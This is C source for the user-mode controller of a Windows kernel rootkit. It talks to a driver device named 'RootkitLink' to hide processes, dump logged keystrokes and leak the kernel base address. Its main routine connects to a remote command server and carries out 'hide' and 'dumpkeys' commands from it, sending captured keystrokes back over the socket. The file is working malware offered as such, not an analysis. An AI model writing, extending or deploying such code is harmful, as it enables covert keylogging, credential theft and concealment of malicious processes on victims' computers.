#include "main.h"




HANDLE hDevice;


int findMyProc(const char* procname) {
    HANDLE hSnapshot;
    PROCESSENTRY32W pe;
    int pid = -1;
    BOOL hResult;

    wchar_t procnameW[MAX_PATH];
    size_t converted = 0;

    errno_t err = mbstowcs_s(&converted, procnameW, MAX_PATH, procname, _TRUNCATE);
    if (err != 0) {
        wprintf(L"[-] Failed to convert process name to wide string. Error: %d\n", err);
        return 0;
    }
    hSnapshot = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (INVALID_HANDLE_VALUE == hSnapshot) return 0;

    pe.dwSize = sizeof(PROCESSENTRY32W);
    hResult = Process32FirstW(hSnapshot, &pe);  // use the wide version

    while (hResult) {
        wprintf(L"Found process: %ls\n", pe.szExeFile);  // Correct printing
        if (_wcsicmp(procnameW, pe.szExeFile) == 0) {
            pid = pe.th32ProcessID;
            break;
        }
        hResult = Process32NextW(hSnapshot, &pe);
    }

    CloseHandle(hSnapshot);
    return pid;
}


void test() {
    ULONGLONG krnelBase = 0;
    DWORD bytesReturned = 0;
    BOOL result = DeviceIoControl(hDevice,
        IOCTL_TEST,
        NULL,
        0,
        (PVOID)&krnelBase,
        sizeof(krnelBase),
        &bytesReturned,
        NULL);


    printf("[+] driver return kernel base : 0x%016llx \n", krnelBase);

    if (!result) {
        printf("[-] DeviceIoControl failed: %lu\n", GetLastError());
    }
}



PCHAR DumpKeylogger(PCHAR buffer , int sizeOfBuffer) {
   
    DWORD bytesReturned;

    BOOL status = DeviceIoControl(
        hDevice, IOCTL_KEYLOGGER,
        NULL, 0, buffer, sizeOfBuffer, &bytesReturned, NULL
    );

    if (status && bytesReturned > 0) {
        printf("[*] Logged keys (%lu bytes):\n%s\n", bytesReturned, buffer);
        return buffer;
    }
    else {
        printf("[-] Failed to dump keylogger. Error: %d\n", GetLastError());
    }
    return NULL;
}
void  unHideProcess(PCHAR processName) {
    DWORD bytesReturned;
    BOOL result = DeviceIoControl(hDevice,
        IOCTL_UNHIDE_PROCESS,
        (PVOID)&processName,
        sizeof(processName),
        NULL,
        0,
        &bytesReturned,
        NULL);
    if (!result) {
        printf("[-] DeviceIoControl failed: %lu\n", GetLastError());
    }
    else {
        printf("[+] Successfully sent ProcessName %s to the driver\n", processName);
    }
}




void Hideprocess(PCHAR processName) {
    DWORD pId = findMyProc((const char*)processName);
    printf("cmd's pId : %lu\n", pId);
    if (pId == -1) {
        printf("process not found ;)\n");
        return;
    }
    DWORD bytesReturned;
    BOOL result = DeviceIoControl(hDevice,
        IOCTL_HIDE_PROCESS,
        (PVOID)&pId,
        sizeof(pId),
        NULL,
        0,
        &bytesReturned,
        NULL);
    if (!result) {
        printf("[-] DeviceIoControl failed: %lu\n", GetLastError());
    }
    else {
        printf("[+] Successfully sent PID %lu to the driver\n", pId);
    }
}


void ConnectToHostAndRelayCommands() {
    WSADATA wsa;
    SOCKET s;
    struct sockaddr_in server;
    char buffer[512];
    PCHAR keysBuffer;

    // Initialize Winsock
    if (WSAStartup(MAKEWORD(2, 2), &wsa) != 0) {
        printf("[-] WSAStartup failed: %d\n", WSAGetLastError());
        return;
    }

    // Create socket
    s = socket(AF_INET, SOCK_STREAM, 0);
    if (s == INVALID_SOCKET) {
        printf("[-] Socket creation failed: %d\n", WSAGetLastError());
        WSACleanup();
        return;
    }

    // Setup the server address structure
    ZeroMemory(&server, sizeof(server));
    server.sin_family = AF_INET;
    server.sin_port = htons(HOST_PORT);

    int pton_result = InetPtonA(AF_INET, HOST_IP, &server.sin_addr);
    if (pton_result != 1) {
        printf("[-] Invalid IP address format: '%s'\n", HOST_IP);
        if (pton_result == 0)
            printf("    -> Format error (not a valid IP string)\n");
        else if (pton_result == -1)
            printf("    -> WSA Error: %d\n", WSAGetLastError());
        closesocket(s);
        WSACleanup();
        return;
    }

    // Connect to server
    if (connect(s, (struct sockaddr*)&server, sizeof(server)) < 0) {
        printf("[-] Connection to host failed: %d\n", WSAGetLastError());
        closesocket(s);
        WSACleanup();
        return;
    }

    printf("[+] Connected to host command server\n");

    while (1) {
        memset(buffer, 0, sizeof(buffer));
        int recv_size = recv(s, buffer, sizeof(buffer) - 1, 0);
        if (recv_size <= 0) {
            printf("[-] Connection closed or error occurred\n");
            break;
        }

        buffer[recv_size] = '\0';
        printf("[>] Command from host: %s\n", buffer);

        // Command parsing
        char command[32] = { 0 }, param[128] = { 0 };
        sscanf_s(buffer, "%31s %127s", command, (unsigned)_countof(command), param, (unsigned)_countof(param));

        if (_stricmp(command, "hide") == 0) {
            Hideprocess(param);
        }
        
        else if (_stricmp(command, "dumpkeys") == 0) {
            CHAR buffer[MAX_KEYLOGGING_KEYS] = { 0 };
            if (DumpKeylogger(buffer, sizeof(buffer))) {
                send(s, buffer, (int)strlen(buffer), 0);
            }
            else {
                char* failMsg = "[-] Keylogger dump failed.\n";
                send(s, failMsg, (int)strlen(failMsg), 0);
            }
        }


       
        else if (_stricmp(command, "test") == 0) {
            test();
        }
        else if (_stricmp(command, "exit") == 0 || _stricmp(command, "close") == 0 || _stricmp(command, "end") == 0) {
            break;
        }

        // Acknowledge command
        send(s, "[*] Command executed\n", strlen("[*] Command executed\n"), 0);
    }

    closesocket(s);
    WSACleanup();
}




int main() {
    CHAR command[32];
    CHAR param[128];
    PCHAR psName;

    hDevice = CreateFileW(L"\\\\.\\RootkitLink",
        GENERIC_READ | GENERIC_WRITE,
        0,
        NULL,
        OPEN_EXISTING,
        FILE_ATTRIBUTE_NORMAL,
        NULL);

    if (hDevice == INVALID_HANDLE_VALUE) {
        printf("[-] Failed to open driver device: %lu\n", GetLastError());
        return 1;
    }

    printf("[+] Connected to driver. Type 'help' for commands.\n");

    ConnectToHostAndRelayCommands();
    //while (1) {
    //    printf("\n>> ");

    //    // Clear buffers
    //    memset(command, 0, sizeof(command));
    //    memset(param, 0, sizeof(param));

    //    // Read command and optional param using scanf_s
    //    int count = scanf_s("%31s", command, (unsigned)_countof(command));

    //    if (count == 1) {
    //        if (_stricmp(command, "exit") == 0 || _stricmp(command, "close") == 0 || _stricmp(command, "end") == 0) {
    //            break;
    //        }
    //        else if (_stricmp(command, "hide") == 0) {
    //            scanf_s(" %127s", param, (unsigned)_countof(param));
    //            if (param[0]) {
    //                Hideprocess(param);
    //            }
    //            else {
    //                printf("[-] Usage: hide <process_name>\n");
    //            }
    //        }
    //        else if (_stricmp(command, "unhide") == 0) {
    //            scanf_s(" %127s", param, (unsigned)_countof(param));
    //            if (param[0]) {
    //                unHideProcess(param);
    //            }
    //            else {
    //                printf("[-] Usage: unhide <process_name>\n");
    //            }
    //        }
    //        else if (_stricmp(command, "test") == 0) {
    //            test();
    //        }
    //        else if (_stricmp(command, "dumpkeys") == 0) {
    //            DumpKeylogger();
    //        }
    //        else if (_stricmp(command, "help") == 0) {
    //            printf("Available commands:\n");
    //            printf("  hide <process_name>\n");
    //            printf("  unhide <process_name>\n");
    //            printf("  dumpkeys\n");
    //            printf("  test\n");
    //            printf("  exit | close | end\n");
    //        }
    //        else {
    //            printf("[-] Unknown command. Type 'help' for a list of commands.\n");
    //        }
    //    }

    //    // Clear leftover input
    //    int ch;
    //    while ((ch = getchar()) != '\n' && ch != EOF);
    //}

    CloseHandle(hDevice);
    return 0;
}